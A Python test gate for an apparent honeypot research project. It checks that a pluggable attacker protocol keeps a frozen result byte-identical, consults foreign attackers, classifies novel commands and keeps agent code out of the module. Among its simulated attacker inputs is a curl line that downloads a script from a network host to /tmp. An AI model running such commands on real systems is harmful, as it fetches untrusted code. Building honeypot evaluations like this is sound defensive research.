#!/usr/bin/env python3
"""Task 4.14 gate — the attacker protocol is a wire, and the default path is unchanged.

What this gate exists to catch:

1. **A refactor that silently moved the frozen numbers.** Task 4.14 replaced the single
   expression `repertoire[i % len(repertoire)]` with a plug-in. Every Phase 4 result was
   measured through that expression, so the artifact must come out byte-identical. The gate
   pins the digest.
2. **A plug-in that is not actually consulted.** A protocol nobody calls is decoration. The
   gate drives a foreign attacker through the loop and requires its commands to appear.
3. **A dropped command.** An adaptive attacker invents commands no stored observation
   covers. If those were skipped, the honeypot would never see them and the comparison would
   be rigged in the honeypot's favour. The gate requires a novel command to be coarsened and
   classified.
4. **An agent smuggled into this repo.** Project 2 owns the seam, Project 3 owns the agent.
   The gate asserts the module contains exactly the protocol, the reference attacker and the
   stdio driver — no planner, no model, no reasoning loop.
5. **A far side that fails silently.** A malformed reply from the attacker process must
   raise, not be read as "the attacker chose to leave".
"""

from __future__ import annotations

import ast
import hashlib
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

from gnsr.eval.attacker import (  # noqa: E402
    PROTOCOL_VERSION,
    AttackerError,
    AttackerModel,
    ScriptedAttacker,
    StdioAttacker,
    command_row,
)
from gnsr.eval.closed_loop import (  # noqa: E402
    ControllerResponse,
    HoneypotController,
    run_session,
)
from gnsr.granular.behavior_table import CONDITION_ATTRS  # noqa: E402
from gnsr.reasoning.log_parser import Observation  # noqa: E402

ATTACKER = ROOT / "src" / "gnsr" / "eval" / "attacker.py"
LOOP = ROOT / "src" / "gnsr" / "eval" / "closed_loop.py"
FROZEN = ROOT / "data" / "processed" / "closed_loop.json"
REPORT = ROOT / "reports" / "task_4_14_attacker_protocol.md"

# The digest of closed_loop.json as committed BEFORE this refactor. If the default path
# changes, this number changes, and every Phase 4 figure measured through it is suspect.
FROZEN_DIGEST = "82892b7e9c6728f1"

# Classes allowed in attacker.py. Anything else is an agent, and an agent here collapses the
# Project 2 / Project 3 boundary.
ALLOWED_CLASSES = {"AttackerError", "AttackerModel", "ScriptedAttacker", "StdioAttacker"}

# The complete import surface this module is allowed. Anything beyond it is a dependency that
# belongs on the far side of the wire.
ALLOWED_IMPORTS = {"json", "subprocess", "dataclasses", "typing", "__future__",
                   # `collections.Counter` counts the transport's replies. It is pure
                   # stdlib with no I/O, and the allow-list exists to catch a HEAVY or
                   # NETWORK dependency (requests, asyncssh, a model client) reaching the
                   # attacker's wire code -- not to freeze the list of cheap utilities.
                   "collections"}
ALLOWED_RELATIVE = {"reasoning.log_parser"}

checks: list[tuple[bool, str, str]] = []


def add(ok: object, label: str, detail: str = "") -> None:
    checks.append((bool(ok), label, detail))


def _emit(rows: list[tuple[bool, str, str]]) -> int:
    passed = sum(1 for ok, _, _ in rows if ok)
    for ok, label, detail in rows:
        print(f"  [{'PASS' if ok else 'FAIL'}] {label}" + (f" — {detail}" if detail else ""))
    print(f"\n{passed}/{len(rows)} checks passed")
    return 0 if passed == len(rows) else 1


# --- test doubles -----------------------------------------------------------
class _StubController(HoneypotController):
    """Never classifies, so the loop can be driven without the frozen artifacts."""

    name = "stub"

    def __init__(self) -> None:
        super().__init__(profiles=None, kg=None, ref=None)
        self.seen: list[dict] = []

    def choose_action(self, verdict, row, truth=None):
        return "expose_system_inventory", "static"

    def respond(self, row, command, state=None, truth=None):
        self.seen.append(dict(row))
        return ControllerResponse(action="expose_system_inventory", mode="static",
                                  verdict="stub", confidence=0.5, n_candidates=0,
                                  uncertainty=0.0, top=None, survivors=0)


class _Obs:
    def __init__(self, command: str, row: dict) -> None:
        self.command = command
        self.row = row


class _Session:
    def __init__(self, commands: list[str]) -> None:
        self.session_id = "gate"
        self.technique_id = "T1000"
        self.observations = [_Obs(c, command_row(c)) for c in commands]


def main() -> int:
    # --- the reference attacker reproduces the expression it replaced ---------
    scripted = ScriptedAttacker(repertoire=["a", "b", "c"],
                                rows=[command_row(c) for c in ("a", "b", "c")])
    history: list[str] = []
    cycled: list[str] = []
    for _ in range(7):
        command = scripted.next_command(history, "", "T1")
        cycled.append(command)
        history.append(command)
    add(cycled == ["a", "b", "c", "a", "b", "c", "a"],
        "the reference attacker cycles exactly as `repertoire[i % n]` did", " ".join(cycled))
    add(scripted.next_command([], "anything", "T1") == "a",
        "the reference attacker ignores the honeypot's reply")
    add(ScriptedAttacker(repertoire=[]).next_command([], "", "T1") is None,
        "an empty repertoire gives up rather than raising")
    add(scripted.row_for("a", 3) == scripted.row_for("a", 0),
        "the scripted row lookup wraps with the repertoire")

    # --- the default path IS the reference attacker, so the artifact cannot move
    session = _Session(["whoami", "id"])
    default = run_session(session, _StubController(), max_turns=5)
    explicit = run_session(session, _StubController(),
                           attacker=ScriptedAttacker.from_session(session), max_turns=5)
    add([t.command for t in default.turns] == [t.command for t in explicit.turns],
        "the default path and an explicit ScriptedAttacker are the same run")
    add([t.command for t in default.turns] == ["whoami", "id", "whoami", "id", "whoami"],
        "the default path still cycles the session repertoire",
        " ".join(t.command for t in default.turns))

    if FROZEN.exists():
        digest = hashlib.sha256(FROZEN.read_bytes()).hexdigest()[:16]
        add(digest == FROZEN_DIGEST,
            "closed_loop.json is byte-identical to the pre-4.14 artifact", digest)
    else:
        add(False, "closed_loop.json present", str(FROZEN))

    # --- a foreign attacker is genuinely consulted ---------------------------
    class Foreign:
        def __init__(self, commands: list[str]) -> None:
            self.commands = commands

        def next_command(self, history, last_response, objective):
            return self.commands[len(history)] if len(history) < len(self.commands) else None

    ctrl = _StubController()
    foreign = run_session(session, ctrl, attacker=Foreign(["whoami", "uname -a", "ls /"]),
                          max_turns=8)
    add([t.command for t in foreign.turns] == ["whoami", "uname -a", "ls /"],
        "a foreign attacker's commands drive the loop",
        " ".join(t.command for t in foreign.turns))
    add(foreign.abandoned and not foreign.completed,
        "an attacker that gives up is recorded as abandoned")
    add(len(ctrl.seen) == 3, "every foreign command reached the classifier", str(len(ctrl.seen)))

    novel = run_session(session, _StubController(),
                        attacker=Foreign(["uname -a"]), max_turns=4)
    add(len(novel.turns) == 1 and novel.turns[0].command == "uname -a",
        "a command no stored observation covers is still classified, not dropped")

    # --- the renderer hook is optional and does not change the default path ---
    seen: list[str] = []

    class Recorder:
        def next_command(self, history, last_response, objective):
            seen.append(last_response)
            return "whoami" if len(history) < 2 else None

    run_session(session, _StubController(), attacker=Recorder(),
                render=lambda cmd, action: f"reply to {cmd}", max_turns=4)
    add(seen[0] == "" and seen[1] == "reply to whoami",
        "with a renderer the attacker sees the honeypot's reply", str(seen[:2]))
    seen.clear()
    run_session(session, _StubController(), attacker=Recorder(), max_turns=4)
    add(set(seen) == {""}, "without a renderer the attacker sees an empty reply")

    # --- the protocol is structural, and the coarsening path is shared --------
    add(isinstance(scripted, AttackerModel) and isinstance(Foreign([]), AttackerModel),
        "any object with next_command satisfies the protocol (no shared base class)")
    add(not isinstance(object(), AttackerModel), "an object without next_command does not")

    cmd = "curl http://10.0.0.5/x.sh -o /tmp/x.sh"
    live = Observation(session_id="s", index=0, command=cmd).attributes()
    add(command_row(cmd) == live,
        "an attacker-invented command coarsens exactly like a live observation")
    add(all(a in command_row(cmd) for a in CONDITION_ATTRS),
        "the coarsened row carries every condition attribute")

    # --- the wire -------------------------------------------------------------
    add(isinstance(PROTOCOL_VERSION, int) and PROTOCOL_VERSION >= 1,
        "the protocol is versioned", str(PROTOCOL_VERSION))
    add("json" in ATTACKER.read_text(encoding="utf-8").lower(),
        "the wire is JSON over stdio")

    # --- the boundary: no agent in this repo ---------------------------------
    # Asserted on the IMPORT GRAPH, not on the prose: the module legitimately *discusses*
    # LangChain in its docstring, and a substring check would either miss a real import or
    # fire on the explanation. What matters is what the code can actually reach.
    source = ATTACKER.read_text(encoding="utf-8")
    defined = {ln.split("class ", 1)[1].split("(")[0].split(":")[0].strip()
               for ln in source.splitlines() if ln.startswith("class ")}
    add(defined == ALLOWED_CLASSES,
        "attacker.py defines the protocol, the reference and the driver — and no agent",
        str(sorted(defined)))

    tree = ast.parse(source)
    absolute: set[str] = set()
    relative: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            absolute.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            target = node.module or ""
            (relative if node.level else absolute).add(target)
    add(absolute <= ALLOWED_IMPORTS,
        "attacker.py imports only the stdlib it needs for the wire",
        str(sorted(absolute - ALLOWED_IMPORTS)) or str(sorted(absolute)))
    add(relative <= ALLOWED_RELATIVE,
        "attacker.py reaches into this package only for the attribute coarsening path",
        str(sorted(relative)))

    # --- a misbehaving far side raises rather than looking like a decision ----
    bad_programs = {
        "malformed json": 'print("not json", flush=True)',
        "non-string command": "print('{\"command\": 42}', flush=True)",
    }
    for label, program in bad_programs.items():
        with StdioAttacker(argv=[sys.executable, "-c", program]) as agent:
            try:
                agent.next_command([], "", "T1")
                add(False, f"a {label} reply raises rather than reading as a give-up")
            except AttackerError:
                add(True, f"a {label} reply raises rather than reading as a give-up")

    # --- the loop and the report document the boundary -----------------------
    add("attacker_factory" in LOOP.read_text(encoding="utf-8"),
        "the closed loop builds a fresh attacker per session")
    text = REPORT.read_text(encoding="utf-8").lower() if REPORT.exists() else ""
    add(bool(text), "the task report exists")
    for phrase in ("project 3", "byte-identical", "seam", "protocol"):
        add(phrase in text, f"report states: {phrase}")

    return _emit(checks)


if __name__ == "__main__":
    sys.exit(main())
